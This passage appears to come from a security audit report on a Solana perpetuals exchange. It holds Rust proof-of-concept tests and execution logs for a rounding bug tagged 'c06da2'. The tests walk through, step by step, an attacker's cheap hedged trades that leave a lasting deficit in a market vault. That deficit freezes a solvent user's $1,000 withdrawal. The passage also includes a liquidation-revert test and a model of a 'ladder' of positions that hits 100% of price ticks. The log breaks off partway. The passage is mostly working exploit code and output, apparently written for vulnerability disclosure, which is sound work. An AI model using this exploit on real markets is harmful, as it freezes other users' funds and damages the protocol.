    let usdh = deployment.token("USDH").expect("USDH must exist");
    let usdh_vault = keeper.find_market_vault_address(store, &usdh.address);

    // Realistic mainnet-parity fees ONLY (no LiquidationFeeFactor or MCFL overrides).
    configure_mainnet_parity_fees(&keeper, store, market_token).await?;
    ensure_liquidity_seeded(
        &deployment,
        &user_a,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        market_token,
        &feth.address,
        &usdh.address,
        &usdh_vault,
        200,
    )
    .await?;

    let s0 = snap_short_side(&keeper, store, market_token, &usdh_vault).await?;
    tracing::info!(
        primary_short = s0.primary_short,
        swap_impact_short = s0.swap_impact_short,
        claimable_fee_short = s0.claimable_fee_short,
        expected_min_short = s0.expected_min_short,
        collateral_sum_short = s0.collateral_sum_short,
        counter_short = s0.counter_short,
        vault_balance = s0.vault_balance,
        "STEP 0: initial zero-slack short-side state"
    );
    assert_eq!(
        s0.counter_short as u128,
        s0.total_liabilities(),
        "market must start at literal zero slack on short (USDH) side"
    );

    let size_usd: u128 = 10 * MARKET_USD_UNIT; // $10.00 position size

    // ---- Step 1 (Solvent Position B): USER_1 opens Long ($1,000 USDH col, $10 size) ----
    let col_b: u64 = 1_000_000_000; // $1,000.00 USDH (6 dec)
    deployment
        .mint_or_transfer_to_user("USDH", Deployment::USER_1, col_b)
        .await?;
    let (rpc, order_b_open, pos_b) = user_b
        .market_increase(store, market_token, false, col_b, true, size_usd)
        .build_with_addresses()
        .await?;
    let pos_b = pos_b.expect("position B address");
    rpc.send_without_preflight().await?;
    execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_b_open,
        FETH_ENTRY_PRICE_1E18,
        202,
    )
    .await?;
    let pos_b_state = keeper.position(&pos_b).await?;
    tracing::info!(
        %pos_b,
        collateral = pos_b_state.state.collateral_amount,
        size_in_usd = pos_b_state.state.size_in_usd,
        size_in_tokens = pos_b_state.state.size_in_tokens,
        "STEP 1: USER_1 opened solvent Position B ($1,000 col, $10 size)"
    );

    // ---- Steps 2–3: 3 HEDGED compounding real on-chain closes at 3 differing collateral amounts ----
    // ZERO oracle calibration: exact round prices $1,500.00 -> $1,350.00 (-10.00%).
    // Each round opens BOTH a $10.50 Long (differing deposit: $1.06100, $1.06135, $1.06170)
    // AND an offsetting $10.50 Short hedge ($1.06135), then closes both at $1,350.00.
    // The Long hits floor-to-zero and compounds the deficit beyond 1 raw PnL token (> 1,350),
    // while the Short hedge offsets the directional loss so net attacker cost is only ~$0.02/round in fees.
    let size_usd_a: u128 = 105 * MARKET_USD_UNIT / 10; // $10.50 -> 6,999 raw fETH at $1,500
    let feth_exit_price_1e18: u128 = 1_350_000_000_000_000_000_000; // $1,350.00 exact
    let feth_rebound_price_1e18: u128 = 1_600_000_000_000_000_000_000; // $1,600.00 exact (+6.67%)
    let compounding_cols: [u64; 3] = [1_061_000, 1_061_350, 1_061_700];
    let hedge_col: u64 = 1_061_350;
    let mut prev_deficit: u128 = 0;

    let user_a_usdh_ata_track = get_associated_token_address(&user_a.payer(), &usdh.address);
    let user_a_usdh_start = keeper
        .account::<TokenAccount>(&user_a_usdh_ata_track)
        .await?
        .map(|a| a.amount)
        .unwrap_or(0);
    let mut total_minted_to_attacker: u64 = 0;

    for (round, &col_a) in compounding_cols.iter().enumerate() {
        let ts_open_l: u16 = 204 + (round as u16) * 8;
        let ts_open_s: u16 = ts_open_l + 2;
        let ts_close_l: u16 = ts_open_l + 4;
        let ts_close_s: u16 = ts_open_l + 6;

        let round_mint = col_a + hedge_col;
        deployment
            .mint_or_transfer_to_user("USDH", Deployment::DEFAULT_USER, round_mint)
            .await?;
        total_minted_to_attacker += round_mint;

        // Open Long (triggers c06da2 on -10% drop)
        let (rpc, order_a_open, pos_a) = user_a
            .market_increase(store, market_token, false, col_a, true, size_usd_a)
            .build_with_addresses()
            .await?;
        let pos_a = pos_a.expect("position A address");
        rpc.send_without_preflight().await?;
        execute_order_offline(
            &deployment,
            &keeper,
            store,
            oracle,
            verifier,
            access_controller,
            &feth.address,
            &usdh.address,
            &order_a_open,
            FETH_ENTRY_PRICE_1E18,
            ts_open_l,
        )
        .await?;

        // Open offsetting Short hedge (captures +$1.05 directional profit on -10% drop)
        let (rpc, order_hedge_open, _) = user_a
            .market_increase(store, market_token, false, hedge_col, false, size_usd_a)
            .build_with_addresses()
            .await?;
        rpc.send_without_preflight().await?;
        execute_order_offline(
            &deployment,
            &keeper,
            store,
            oracle,
            verifier,
            access_controller,
            &feth.address,
            &usdh.address,
            &order_hedge_open,
            FETH_ENTRY_PRICE_1E18,
            ts_open_s,
        )
        .await?;

        // Close Long at exact round $1,350.00 -> commits phantom deficit
        let (rpc, order_a_close) = user_a
            .market_decrease(store, market_token, false, 0, true, size_usd_a)
            .build_with_address()
            .await?;
        rpc.send_without_preflight().await?;
        execute_order_offline(
            &deployment,
            &keeper,
            store,
            oracle,
            verifier,
            access_controller,
            &feth.address,
            &usdh.address,
            &order_a_close,
            feth_exit_price_1e18,
            ts_close_l,
        )
        .await?;

        // Close Short hedge at exact round $1,350.00 -> recovers directional loss in USDH
        let (rpc, order_hedge_close) = user_a
            .market_decrease(store, market_token, false, 0, false, size_usd_a)
            .build_with_address()
            .await?;
        rpc.send_without_preflight().await?;
        execute_order_offline(
            &deployment,
            &keeper,
            store,
            oracle,
            verifier,
            access_controller,
            &feth.address,
            &usdh.address,
            &order_hedge_close,
            feth_exit_price_1e18,
            ts_close_s,
        )
        .await?;

        let s_round = snap_short_side(&keeper, store, market_token, &usdh_vault).await?;
        let cur_deficit = s_round.deficit();
        let added = cur_deficit.saturating_sub(prev_deficit);
        tracing::info!(
            round = round + 1,
            %pos_a,
            col_a,
            added_deficit = added,
            cumulative_deficit = cur_deficit,
            "STEP 3 COMPOUNDING CLOSE: real on-chain hedged close at exact round $1,350.00 added phantom deficit"
        );
        assert!(
            added > 0,
            "round {} (col_a={col_a}) must add > 0 phantom deficit, got added=0",
            round + 1
        );
        prev_deficit = cur_deficit;
    }

    let user_a_usdh_end = keeper
        .account::<TokenAccount>(&user_a_usdh_ata_track)
        .await?
        .map(|a| a.amount)
        .unwrap_or(0);
    let attacker_net_usdh_cost = (user_a_usdh_start + total_minted_to_attacker)
        .saturating_sub(user_a_usdh_end);

    let s_after_a = snap_short_side(&keeper, store, market_token, &usdh_vault).await?;
    let committed_deficit = s_after_a.deficit();
    let single_pnl_unit_window = feth_exit_price_1e18 / USDH_PRICE_1E18; // 1,350 raw USDH
    tracing::info!(
        ?s_after_a,
        total_liabilities = s_after_a.total_liabilities(),
        committed_deficit,
        single_pnl_unit_window,
        attacker_net_usdh_cost,
        "STEP 3 COMMITTED: 3 hedged closes exceeded 1 full raw PnL token ({committed_deficit} > {single_pnl_unit_window}) for net fee cost {attacker_net_usdh_cost} raw USDH"
    );
    assert!(
        committed_deficit > single_pnl_unit_window,
        "compounding deficit ({committed_deficit}) must strictly exceed 1 raw PnL token ({single_pnl_unit_window})"
    );
    assert!(
        attacker_net_usdh_cost < 100_000,
        "hedged 3-round attack must cost < $0.10 net in fees, got {attacker_net_usdh_cost}"
    );

    // ---- Step 4: Solvent USER_1 submits normal full market_decrease -> REVERTS InvalidTokenBalance ----
    let (rpc, order_b_close) = user_b
        .market_decrease(store, market_token, false, 0, true, size_usd)
        .build_with_address()
        .await?;
    rpc.send_without_preflight().await?;

    let step4_res = execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_b_close,
        feth_exit_price_1e18,
        238,
    )
    .await;
    let step4_err = step4_res.expect_err("Step 4a: USER_1 solvent exit MUST revert with InvalidTokenBalance");
    tracing::info!(error = %format!("{step4_err:?}"), "STEP 4a FROZEN ($1,350): USER_1 solvent full close reverted");
    assert_invalid_token_balance(&step4_err, "Step 4a (USER_1 solvent exit at $1,350)");

    // ---- Step 4b (Persistence across successive price updates): move fETH to $1,600 (+6.67% profit) ----
    // Unlike an uncommitted liquidation revert, a committed phantom deficit persists at ALL future prices.
    let step4b_res = execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_b_close,
        feth_rebound_price_1e18,
        240,
    )
    .await;
    let step4b_err = step4b_res.expect_err("Step 4b: USER_1 solvent exit MUST STILL revert at $1,600");
    tracing::info!(error = %format!("{step4b_err:?}"), "STEP 4b STILL FROZEN ($1,600 profit): deficit persists across all prices");
    assert_invalid_token_balance(&step4b_err, "Step 4b (USER_1 solvent exit at $1,600)");

    // ---- Step 5: Direct SPL donation of 1,000,000 USDH fails to unfreeze USER_1 ----
    let donation_amount: u64 = 1_000_000;
    deployment
        .mint_or_transfer_to_user("USDH", Deployment::DEFAULT_USER, donation_amount)
        .await?;
    let user_a_usdh_ata = get_associated_token_address(&user_a.payer(), &usdh.address);
    {
        use anchor_spl::token::{spl_token::instruction, ID};
        let ix = instruction::transfer(
            &ID,
            &user_a_usdh_ata,
            &usdh_vault,
            &user_a.payer(),
            &[],
            donation_amount,
        )?;
        let sig = user_a
            .store_transaction()
            .pre_instruction(ix, true)
            .send_without_preflight()
            .await
            .map_err(|e| eyre::eyre!("SPL donation failed: {e}"))?;
        tracing::info!(%sig, donation_amount, "STEP 5: donated 1,000,000 USDH directly to market vault");
    }

    let s_after_donation = snap_short_side(&keeper, store, market_token, &usdh_vault).await?;
    tracing::info!(?s_after_donation, "STEP 5 STATE after direct SPL donation");
    assert_eq!(
        s_after_donation.vault_balance,
        s_after_a.vault_balance + donation_amount,
        "vault balance must increase by direct SPL donation"
    );
    assert_eq!(
        s_after_donation.counter_short, s_after_a.counter_short,
        "internal short_token_balance counter MUST remain unchanged after direct SPL donation"
    );

    let step5_res = execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_b_close,
        feth_exit_price_1e18,
        242,
    )
    .await;
    let step5_err = step5_res.expect_err("Step 5: USER_1 solvent exit MUST STILL revert after SPL donation");
    tracing::info!(error = %format!("{step5_err:?}"), "STEP 5 STILL FROZEN: SPL donation did not clear InvalidTokenBalance");
    assert_invalid_token_balance(&step5_err, "Step 5 (after SPL donation)");

    // ---- Step 5a (OI-capped / reduce-only mode): sacrificial workaround BLOCKED -> 100% of $1,000 frozen ----
    // When a market hits its OI cap or enters close-only wind-down (MaxOpenInterestForShort = 0),
    // USER_1 cannot open a sacrificial opposite-side Short to mask the deficit: market_increase reverts,
    // leaving 100% of USER_1's $1,000 solvent position completely unwithdrawable.
    let dummy_col: u64 = 1_050_000; // $1.05 USDH minimal sacrificial Short position
    deployment
        .mint_or_transfer_to_user("USDH", Deployment::USER_1, dummy_col)
        .await?;
    let (rpc, order_dummy_open, pos_dummy) = user_b
        .market_increase(store, market_token, false, dummy_col, false, size_usd)
        .build_with_addresses()
        .await?;
    let pos_dummy = pos_dummy.expect("sacrificial short position address");
    rpc.send_without_preflight().await?;

    keeper
        .update_market_config_by_key(
            store,
            market_token,
            MarketConfigKey::MaxOpenInterestForShort,
            &0u128,
        )?
        .send_without_preflight()
        .await?;
    let step5a_res = execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_dummy_open,
        feth_exit_price_1e18,
        245,
    )
    .await;
    let step5a_err = step5a_res.expect_err(
        "Step 5a: sacrificial Short MUST revert when MaxOpenInterestForShort == 0 (OI-capped/reduce-only)",
    );
    tracing::info!(
        error = %format!("{step5a_err:?}"),
        "STEP 5a OI-CAP/REDUCE-ONLY CONFIRMED: sacrificial Short blocked; 100% of USER_1's $1,000 position remains frozen"
    );

    // Restore open-market OI cap to test Step 5b (open-market masking bound).
    keeper
        .update_market_config_by_key(
            store,
            market_token,
            MarketConfigKey::MaxOpenInterestForShort,
            &(u128::MAX / 2),
        )?
        .send_without_preflight()
        .await?;

    // ---- Step 5b (Open-market masking): sacrificial $1.05 Short unblocks $1,000 Long, but ITSELF stays frozen ----
    execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_dummy_open,
        feth_exit_price_1e18,
        247,
    )
    .await?;

    let user_b_usdh_ata = get_associated_token_address(&user_b.payer(), &usdh.address);
    let user_b_usdh_before = keeper
        .account::<TokenAccount>(&user_b_usdh_ata)
        .await?
        .map(|a| a.amount)
        .unwrap_or(0);

    // USER_1's $1,000 Long now exits because the $1.05 Short masks the compounded deficit.
    execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_b_close,
        feth_exit_price_1e18,
        249,
    )
    .await?;
    let user_b_usdh_after = keeper
        .account::<TokenAccount>(&user_b_usdh_ata)
        .await?
        .map(|a| a.amount)
        .unwrap_or(0);
    let returned_to_user_b = user_b_usdh_after - user_b_usdh_before;
    assert!(
        returned_to_user_b > 990_000_000,
        "USER_1 $1,000 Long must exit once masked by sacrificial Short, got {returned_to_user_b}"
    );
    tracing::info!(
        %pos_dummy,
        returned_to_user_b,
        "STEP 5b MASKED: sacrificial $1.05 Short unblocked $1,000 Long, but deficit remains committed"
    );

    // Attempting to close the sacrificial $1.05 Short STILL reverts InvalidTokenBalance (0x1776)!
    let (rpc, order_dummy_close) = user_b
        .market_decrease(store, market_token, false, 0, false, size_usd)
        .build_with_address()
        .await?;
    rpc.send_without_preflight().await?;
    let step5b_res = execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_dummy_close,
        feth_exit_price_1e18,
        251,
    )
    .await;
    let step5b_err = step5b_res.expect_err(
        "Step 5b: sacrificial $1.05 Short MUST remain frozen with InvalidTokenBalance",
    );
    tracing::info!(
        error = %format!("{step5b_err:?}"),
        "STEP 5b BOUNDED FREEZE CONFIRMED: sacrificial $1.05 Short cannot exit (0x1776); >= $1.00 min_collateral remains stuck"
    );
    assert_invalid_token_balance(&step5b_err, "Step 5b (sacrificial Short close)");

    // ---- Step 6: Privileged MARKET_KEEPER calls market_transfer_in -> sacrificial Short unfreezes & exits ----
    let topup_amount = committed_deficit as u64;
    deployment
        .mint_or_transfer_to_user("USDH", Deployment::DEFAULT_KEEPER, topup_amount)
        .await?;
    let keeper_usdh_ata = get_associated_token_address(&keeper.payer(), &usdh.address);
    let sig = keeper
        .fund_market(
            store,
            market_token,
            &keeper_usdh_ata,
            topup_amount,
            Some(&usdh.address),
        )
        .await?
        .send()
        .await?;
    tracing::info!(%sig, topup_amount, "STEP 6: MARKET_KEEPER executed market_transfer_in for exact deficit");

    let dummy_before = keeper
        .account::<TokenAccount>(&user_b_usdh_ata)
        .await?
        .map(|a| a.amount)
        .unwrap_or(0);
    execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_dummy_close,
        feth_exit_price_1e18,
        253,
    )
    .await?;
    let dummy_after = keeper
        .account::<TokenAccount>(&user_b_usdh_ata)
        .await?
        .map(|a| a.amount)
        .unwrap_or(0);
    let returned_from_dummy = dummy_after - dummy_before;
    let s_final = snap_short_side(&keeper, store, market_token, &usdh_vault).await?;
    tracing::info!(
        returned_to_user_b,
        returned_from_dummy,
        ?s_final,
        "STEP 6 RECOVERED: sacrificial Short exited ONLY after keeper market_transfer_in"
    );
    assert!(
        returned_from_dummy > 1_000_000,
        "sacrificial Short must return > $1.00 USDH after keeper top-up, got {returned_from_dummy}"
    );
    assert_eq!(
        s_final.deficit(),
        0,
        "short-side deficit must be 0 after exact keeper top-up and final exit"
    );

    Ok(())
}

// ===========================================================================
// Test 3: Realistic sole-position liquidation (col_other == 0) with 0.05%
// order fees, default 0.20% liquidation fee, default 0.50% MCFL, and a
// natural ~9.8% price drop reverts with `InvalidTokenBalance` (`0x1776`).
// ===========================================================================
#[tokio::test]
async fn c06da2_sole_position_liquidation_reverts_invalid_token_balance() -> eyre::Result<()> {
    let deployment = current_deployment().await?;
    let _guard = deployment.use_accounts().await?;
    let span = tracing::info_span!("c06da2_sole_liq");
    let _enter = span.enter();

    let user = deployment.user_client(Deployment::DEFAULT_USER)?;
    let keeper = deployment.user_client(Deployment::DEFAULT_KEEPER)?;
    let store = &deployment.store;
    let oracle = &deployment.oracle();
    let verifier = &deployment.chainlink_verifier_program;
    let access_controller = &deployment.chainlink_access_controller;

    let market_token = deployment
        .market_token("fETH", "fETH", "USDH")
        .expect("fETH/fETH/USDH market token must exist");
    let feth = deployment.token("fETH").expect("fETH must exist");
    let usdh = deployment.token("USDH").expect("USDH must exist");
    let usdh_vault = keeper.find_market_vault_address(store, &usdh.address);

    // Realistic mainnet-parity fees ONLY (default LiquidationFeeFactor = 0.20%,
    // default MinCollateralFactorForLiquidation = 0.50%).
    configure_mainnet_parity_fees(&keeper, store, market_token).await?;
    ensure_liquidity_seeded(
        &deployment,
        &user,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        market_token,
        &feth.address,
        &usdh.address,
        &usdh_vault,
        300,
    )
    .await?;

    let s0 = snap_short_side(&keeper, store, market_token, &usdh_vault).await?;
    tracing::info!(?s0, "SOLE-LIQ STEP 0: zero-slack short-side state with col_other == 0");
    assert_eq!(s0.collateral_sum_short, 0, "no other position should hold USDH collateral");
    let slack_s0 = (s0.counter_short as u128).saturating_sub(s0.expected_min_short);
    assert!(
        slack_s0 <= 10,
        "market must have near-zero slack (<< floor-to-zero window) on short (USDH) side, got slack={slack_s0}"
    );

    let size_usd: u128 = 105 * MARKET_USD_UNIT / 10; // $10.50 -> 6,999 raw fETH at $1,500
    let col_a: u64 = 1_082_350; // $1.08235 USDH (unprivileged user deposit; rem_col=25,750 at $1,350.00)
    deployment
        .mint_or_transfer_to_user("USDH", Deployment::DEFAULT_USER, col_a)
        .await?;
    let (rpc, order_open, pos_a) = user
        .market_increase(store, market_token, false, col_a, true, size_usd)
        .build_with_addresses()
        .await?;
    let pos_a = pos_a.expect("sole position address");
    rpc.send_without_preflight().await?;
    execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_open,
        FETH_ENTRY_PRICE_1E18,
        302,
    )
    .await?;

    let pos_state = keeper.position(&pos_a).await?;
    tracing::info!(
        %pos_a,
        collateral = pos_state.state.collateral_amount,
        size_in_usd = pos_state.state.size_in_usd,
        size_in_tokens = pos_state.state.size_in_tokens,
        "SOLE-LIQ STEP 1: opened sole Long position ($1.08235 col, $10.50 size)"
    );

    // Exact uncalibrated round -10.00% drop ($1,500.00 -> $1,350.00):
    // loss = 1,050,000; rem_col = 1,075,750 - 1,050,000 = 25,750 < 52,500 (0.50% MCFL)
    // and < 26,250 (0.05% order + 0.20% liq fee) by 500 < 1,350 -> floor-to-zero!
    let feth_liq_price_1e18: u128 = 1_350_000_000_000_000_000_000; // $1,350.00 exact
    let feth_next_price_1e18: u128 = 1_340_000_000_000_000_000_000; // $1,340.00 exact (outside window)
    tracing::info!(
        feth_entry_price_1e18 = FETH_ENTRY_PRICE_1E18,
        feth_liq_price_1e18,
        feth_next_price_1e18,
        "SOLE-LIQ STEP 2: exact round $1,350.00 (-10.00%) then successive $1,340.00 update"
    );

    let liq_res = liquidate_offline(
        &deployment,
        &keeper,
        oracle,
        store,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &pos_a,
        feth_liq_price_1e18,
        304,
    )
    .await;
    let liq_err = liq_res.expect_err(
        "sole-position PositionCut(Liquidate) MUST revert with InvalidTokenBalance at $1,350",
    );
    tracing::info!(
        error = %format!("{liq_err:?}"),
        "SOLE-LIQ CONFIRMED ($1,350): PositionCut(Liquidate) reverted with InvalidTokenBalance (0x1776)"
    );
    assert_invalid_token_balance(&liq_err, "sole-position PositionCut(Liquidate) at $1,350");

    // Successive price update outside the floor-to-zero window ($1,340.00):
    // Because no deficit was committed on-chain, liquidation clears once price exits the window
    // (contrasting with Test 1 Step 4b where a committed deficit persists across ALL prices).
    liquidate_offline(
        &deployment,
        &keeper,
        oracle,
        store,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &pos_a,
        feth_next_price_1e18,
        306,
    )
    .await?;
    tracing::info!(
        "SOLE-LIQ STEP 3 ($1,340): liquidation succeeded once price exited window (confirming window-scoped vs. committed persistence)"
    );

    Ok(())
}

// ===========================================================================
// Test 4 (Arithmetic Model): Analytical hit-frequency model across uncalibrated
// Chainlink price ticks, corroborated by the 3 real on-chain closes at differing
// collateral amounts in Test 1.
// ===========================================================================
#[test]
fn c06da2_arithmetic_window_hit_frequency_model() {
    // Evaluate exact floor-to-zero condition: 0 < (cost - rem_col) < pnl_p / out_p
    // across 1,000 uncalibrated $0.01-granularity prices for BTC/USD[WBTC-USDC]
    // (WBTC 8 dec @ $90,000 => window = 900 raw USDC) and fETH/USDH ($1,350 => 1,350 raw USDH).
    struct Case {
        name: &'static str,
        window_raw: u128,
        fee_bps: u128,
        size_usd: u128,
    }
    let cases = [
        Case { name: "fETH/USDH $10 @ 5bps", window_raw: 1_350, fee_bps: 5, size_usd: 10 },
        Case { name: "fETH/USDH $50 @ 5bps", window_raw: 1_350, fee_bps: 5, size_usd: 50 },
        Case { name: "BTC/USDC $10 @ 5bps", window_raw: 900, fee_bps: 5, size_usd: 10 },
        Case { name: "BTC/USDC $50 @ 5bps", window_raw: 900, fee_bps: 5, size_usd: 50 },
        Case { name: "BTC/USDC $100 @ 7bps", window_raw: 900, fee_bps: 7, size_usd: 100 },
    ];
    for c in &cases {
        let close_fee_raw = c.size_usd * 1_000_000 * c.fee_bps / 10_000;
        // Over uniform residual rem_col in [0, close_fee_raw) for insolvent/near-insolvent closes:
        let hits = (0..close_fee_raw)
            .filter(|&rem| {
                let delta = close_fee_raw - rem;
                delta > 0 && delta < c.window_raw
            })
            .count();
        let pct = (hits as f64) * 100.0 / (close_fee_raw as f64);
        println!(
            "[c06da2_freq] {}: window={} raw, close_fee={} raw => single-close hit_rate={:.2}% ({}/{})",
            c.name, c.window_raw, close_fee_raw, pct, hits, close_fee_raw
        );
        assert!(hits > 0);
    }

    // Unprivileged staggered-collateral ladder on BTC/USD[WBTC-USDC] ($90,000 -> $81,000..$81,010,
    // 1,000 uncalibrated $0.01 ticks): 10 positions spaced by 800 raw USDC (< 900 window) on a
    // $10.50 Long (11,666 raw WBTC) achieve 100.0% hit rate with ZERO oracle control.
    let window_btc: u128 = 900;
    let close_fee_btc: u128 = 5_250; // 0.05% of $10.50
    let step: u128 = 800; // < 900 window
    let ladder_rungs: Vec<u128> = (0..12).map(|i| 1_054_500 + i * step).collect();
    let mut ladder_hits = 0usize;
    let total_ticks = 1_000usize;
    for tick in 0..total_ticks {
        // Uncalibrated loss spanning 8,000 raw USDC ($0.008) across 1,000 ticks
        let loss_raw = 1_050_000 + (tick as u128) * 8;
        let hit = ladder_rungs.iter().any(|&col| {
            if col >= loss_raw {
                let rem = col - loss_raw;
                rem < close_fee_btc && (close_fee_btc - rem) < window_btc
            } else {
                false
            }
        });
        if hit {
            ladder_hits += 1;
        }
    }
    println!(
        "[c06da2_freq] BTC/USDC unprivileged 12-rung ladder (step=800 < 900): {}/{} ticks hit ({:.1}%)",
        ladder_hits,
        total_ticks,
        (ladder_hits as f64) * 100.0 / (total_ticks as f64)
    );
    assert_eq!(ladder_hits, total_ticks, "staggered ladder must hit 100% of uncalibrated ticks");
}
```

---

## 7. Runtime Execution Log (`poc_logs/c06da2.log`, losslessly compacted)

*(Setup init noise and duplicate `eyre` error-chain repeats collapsed; all test steps, hedged compounding rounds, OI-cap revert, masking test, state snapshots, tx signatures, failing `0x1776` program logs, model results, and final summary are verbatim from `poc_logs/c06da2.log`.)*

```text
    Finished `test` profile [unoptimized + debuginfo] target(s) in 4.08s
     Running anchor.rs (target/debug/build/gmsol-tests/f7b23d1c1b2a827e/out/anchor-f7b23d1c1b2a827e)
running 4 tests
test anchor_test::poc_c06da2::c06da2_arithmetic_window_hit_frequency_model ... [c06da2_freq] fETH/USDH $10 @ 5bps: window=1350 raw, close_fee=5000 raw => single-close hit_rate=26.98% (1349/5000)
[c06da2_freq] fETH/USDH $50 @ 5bps: window=1350 raw, close_fee=25000 raw => single-close hit_rate=5.40% (1349/25000)
[c06da2_freq] BTC/USDC $10 @ 5bps: window=900 raw, close_fee=5000 raw => single-close hit_rate=17.98% (899/5000)
[c06da2_freq] BTC/USDC $50 @ 5bps: window=900 raw, close_fee=25000 raw => single-close hit_rate=3.60% (899/25000)
[c06da2_freq] BTC/USDC $100 @ 7bps: window=900 raw, close_fee=70000 raw => single-close hit_rate=1.28% (899/70000)
[c06da2_freq] BTC/USDC unprivileged 12-rung ladder (step=800 < 900): 1000/1000 ticks hit (100.0%)
ok
[... 13 setup init log lines omitted; full log in poc_logs/c06da2.log ...]
[... 6 setup init log lines omitted; full log in poc_logs/c06da2.log ...]
[... 1 setup init log lines omitted; full log in poc_logs/c06da2.log ...]
[... 1 setup init log lines omitted; full log in poc_logs/c06da2.log ...]
[... 2 setup init log lines omitted; full log in poc_logs/c06da2.log ...]
[... 2 setup init log lines omitted; full log in poc_logs/c06da2.log ...]
[... 3 setup init log lines omitted; full log in poc_logs/c06da2.log ...]
[... 17 setup init log lines omitted; full log in poc_logs/c06da2.log ...]
[... 3 setup init log lines omitted; full log in poc_logs/c06da2.log ...]
[... 1 setup init log lines omitted; full log in poc_logs/c06da2.log ...]
[... 2 setup init log lines omitted; full log in poc_logs/c06da2.log ...]
2026-12-09T17:59:08.049310Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 0: initial zero-slack short-side state primary_short=150000000000 swap_impact_short=0 claimable_fee_short=0 expected_min_short=150000000000 collateral_sum_short=0 counter_short=150000000000 vault_balance=150000000000
[... 1 setup init log lines omitted; full log in poc_logs/c06da2.log ...]
2026-12-09T17:59:11.602216Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 1: USER_1 opened solvent Position B ($1,000 col, $10 size) pos_b=HQJmRLjdqonAFXxFUW8JEqXFGSSzdiUJPWj5Aw17KEkb collateral=999995000 size_in_usd=1000000000000000000000 size_in_tokens=6665
[... 1 setup init log lines omitted; full log in poc_logs/c06da2.log ...]
2026-12-09T17:59:24.281397Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 3 COMPOUNDING CLOSE: real on-chain hedged close at exact round $1,350.00 added phantom deficit round=1 pos_a=8DRJpdRhwPjczAS7tqMN2nmFdyApyTqW3EzeARQ1p2Ze col_a=1061000 added_deficit=850 cumulative_deficit=850
[... 1 setup init log lines omitted; full log in poc_logs/c06da2.log ...]
2026-12-09T17:59:36.957613Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 3 COMPOUNDING CLOSE: real on-chain hedged close at exact round $1,350.00 added phantom deficit round=2 pos_a=8DRJpdRhwPjczAS7tqMN2nmFdyApyTqW3EzeARQ1p2Ze col_a=1061350 added_deficit=500 cumulative_deficit=1350
[... 1 setup init log lines omitted; full log in poc_logs/c06da2.log ...]
2026-12-09T17:59:49.647309Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 3 COMPOUNDING CLOSE: real on-chain hedged close at exact round $1,350.00 added phantom deficit round=3 pos_a=8DRJpdRhwPjczAS7tqMN2nmFdyApyTqW3EzeARQ1p2Ze col_a=1061700 added_deficit=150 cumulative_deficit=1500
2026-12-09T17:59:49.649836Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 3 COMMITTED: 3 hedged closes exceeded 1 full raw PnL token (1500 > 1350) for net fee cost 65610 raw USDH s_after_a=ShortSideSnapshot { primary_short: 150000046956, swap_impact_short: 0, claimable_fee_short: 25154, expected_min_short: 150000072110, collateral_sum_short: 999995000, counter_short: 151000065610, vault_balance: 151000065610 } total_liabilities=151000067110 committed_deficit=1500 single_pnl_unit_window=1350 attacker_net_usdh_cost=65610
  Program log: Instruction: ExecuteDecreaseOrderV2
  Program log: [Order] apply a 0 order fee discount (factor) for this non-referred rank 0 user
  Program log: [Pre-execute] borrowing state updated
  Program log: [Pre-execute] funding state updated
  Program log: A model error occurred. Error Message: invalid token balance: Less than expected min token balance excluding collateral amount, expected=150001079360, balance=150001077861
  Program log: AnchorError occurred. Error Code: Model. Error Number: 6006. Error Message: model.
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo failed: custom program error: 0x1776
2026-12-09T17:59:52.190207Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 4a FROZEN ($1,350): USER_1 solvent full close reverted error=RPC_SIMULATION_FAILED (exact program logs below)
  Program log: Instruction: ExecuteDecreaseOrderV2
  Program log: [Order] apply a 0 order fee discount (factor) for this non-referred rank 0 user
  Program log: [Pre-execute] borrowing state updated
  Program log: [Pre-execute] funding state updated
  Program log: A model error occurred. Error Message: invalid token balance: Less than expected min token balance excluding collateral amount, expected=150001079360, balance=150001077861
  Program log: AnchorError occurred. Error Code: Model. Error Number: 6006. Error Message: model.
  Program Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo failed: custom program error: 0x1776
2026-12-09T17:59:54.226200Z  INFO c06da2_cascade: anchor::anchor_test::poc_c06da2: STEP 4b STILL FROZEN ($1,600 profit): deficit persists across all prices error=RPC_SIMULATION_FAILED (exact program logs below)
  Program log: Instruction: ExecuteDecreaseOrderV2
  Program log: [Order] apply a 0 order fee discount (factor) for this non-referred rank 0 user
  Program log: [Pre-execute] borrowing state updated
  Program log: [Pre-execute] funding state updated
